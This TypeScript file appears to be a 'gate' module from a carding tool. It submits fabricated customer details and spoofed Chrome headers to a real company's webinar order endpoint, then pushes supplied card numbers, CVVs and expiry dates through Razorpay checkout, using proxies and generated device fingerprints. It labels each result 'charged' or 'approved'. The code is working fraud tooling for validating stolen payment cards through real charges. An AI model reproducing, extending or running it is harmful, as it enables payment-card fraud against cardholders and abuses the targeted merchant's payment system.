import type { GateModule } from "@/models/gate";
import { classifyPayload, responses } from "@/gates/razorpay/responses";
import {
  createClientFingerprint,
  createRazorpayClient,
  fetchCheckoutSession,
  fetchForex,
  fetchIin,
} from "@/gates/razorpay/client";
import type { RazorpayOrder } from "@/gates/razorpay/client";

const orderUrl = "https://testdash.fortunecloudindia.com/api/api/webinar/create-order";
const siteOrigin = "https://www.fortunecloudindia.com";
const webinarTopic = "AI Powered Cyber Security";
const fallbackAmount = 900;
const userAgent =
  "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/159.0.0.0 Safari/537.36";

const emailDomains = ["gmail.com", "outlook.com", "indigobook.com"];

function pick<T>(list: readonly T[]): T {
  return list[Math.floor(Math.random() * list.length)] as T;
}

function randomDigits(length: number): string {
  let out = "";
  for (let index = 0; index < length; index += 1) {
    out += String(Math.floor(Math.random() * 10));
  }
  return out;
}

function randomEmail(): string {
  return `darkcheck${randomDigits(8)}@${pick(emailDomains)}`;
}

function randomMobile(): string {
  return `6${randomDigits(9)}`;
}

type OrderResponse = {
  readonly success?: unknown;
  readonly orderId?: unknown;
  readonly amount?: unknown;
  readonly currency?: unknown;
  readonly keyId?: unknown;
};

type FortuneOrder = {
  readonly order: RazorpayOrder;
  readonly keyId: string;
};

async function createOrder(nativeFetch: typeof fetch, proxyUrl: string | undefined): Promise<FortuneOrder> {
  const email = randomEmail();
  const mobile = randomMobile();
  const body = {
    name: "Rahul Sarkar",
    mobile,
    email,
    webinarTopic,
    source: "direct",
    utmSource: "direct",
    utmMedium: "none",
    utmCampaign: "direct_visit",
  };
  const init: RequestInit = {
    method: "POST",
    headers: {
      accept: "application/json, text/plain, */*",
      "accept-language": "en-US,en;q=0.9",
      "cache-control": "no-cache",
      "content-type": "application/json",
      origin: siteOrigin,
      pragma: "no-cache",
      priority: "u=1, i",
      referer: `${siteOrigin}/`,
      "sec-ch-ua": '"Google Chrome";v="159", "Not/A)Brand";v="8", "Chromium";v="159"',
      "sec-ch-ua-mobile": "?0",
      "sec-ch-ua-platform": '"Windows"',
      "sec-fetch-dest": "empty",
      "sec-fetch-mode": "cors",
      "sec-fetch-site": "same-site",
      "user-agent": userAgent,
    },
    body: JSON.stringify(body),
  };
  const response = proxyUrl
    ? await nativeFetch(orderUrl, { ...init, proxy: proxyUrl } as RequestInit & { proxy: string })
    : await nativeFetch(orderUrl, init);
  const text = await response.text();
  if (response.status >= 400) {
    return Promise.reject(new Error(`Order failed (${response.status})`));
  }
  let parsed: OrderResponse;
  try {
    parsed = JSON.parse(text) as OrderResponse;
  } catch {
    return Promise.reject(new Error("Invalid order response"));
  }
  if (parsed.success !== true) {
    return Promise.reject(new Error("Order rejected"));
  }
  const orderId = typeof parsed.orderId === "string" ? parsed.orderId : "";
  const keyId = typeof parsed.keyId === "string" ? parsed.keyId : "";
  if (!orderId || !keyId) {
    return Promise.reject(new Error("Order details missing"));
  }
  const amount =
    typeof parsed.amount === "number" && Number.isFinite(parsed.amount) && parsed.amount > 0
      ? parsed.amount
      : fallbackAmount;
  const currency = typeof parsed.currency === "string" && parsed.currency ? parsed.currency : "INR";
  return { order: { id: orderId, amount, currency }, keyId };
}

function formatAmount(amount: number, currency: string): string {
  const symbol = currency === "INR" ? "₹" : `${currency} `;
  const value = amount / 100;
  const text = Number.isInteger(value) ? String(value) : value.toFixed(2);
  return `${symbol}${text}`;
}

export const gate: GateModule = {
  command: "fcw",
  category: "charge",
  async check({ card, parsedProxy, fetch: nativeFetch }) {
    const proxyUrl = parsedProxy?.url;
    try {
      const { order, keyId } = await createOrder(nativeFetch, proxyUrl);
      const label = `Charged ${formatAmount(order.amount, order.currency)}`;

      const fingerprint = createClientFingerprint();
      const session = await fetchCheckoutSession(nativeFetch, proxyUrl, fingerprint);
      const iin = await fetchIin(
        nativeFetch,
        proxyUrl,
        fingerprint,
        order.id,
        session.sessionToken,
        card.number,
      );
      const forex = await fetchForex(
        nativeFetch,
        proxyUrl,
        fingerprint,
        order,
        session.sessionToken,
        keyId,
        iin,
      );

      const client = await createRazorpayClient({
        fetch: nativeFetch,
        proxyUrl,
        order,
        sessionToken: session.sessionToken,
        keyId,
        fingerprint,
        checkoutId: fingerprint.deviceId,
        iin,
        forex,
      });

      const payment = await client.pay({
        number: card.number,
        cvv: card.cvv,
        month: card.month,
        year: card.year,
      });

      if (payment.kind === "success") {
        return responses.charged(label);
      }
      if (payment.kind === "auth") {
        const auth = await client.completeAuth(payment.authUrl, payment.paymentId);
        if (auth.kind === "success") {
          return responses.charged(label);
        }
        if (auth.kind === "challenge") {
          return responses.approved(auth.description);
        }
        return classifyPayload({ error: { description: auth.description, reason: auth.reason } });
      }
      return classifyPayload({ error: { description: payment.description, reason: payment.reason } });
    } catch (error) {
      const message = error instanceof Error ? error.message : "Gate request failed";
      return responses.error(message);
    }
  },
};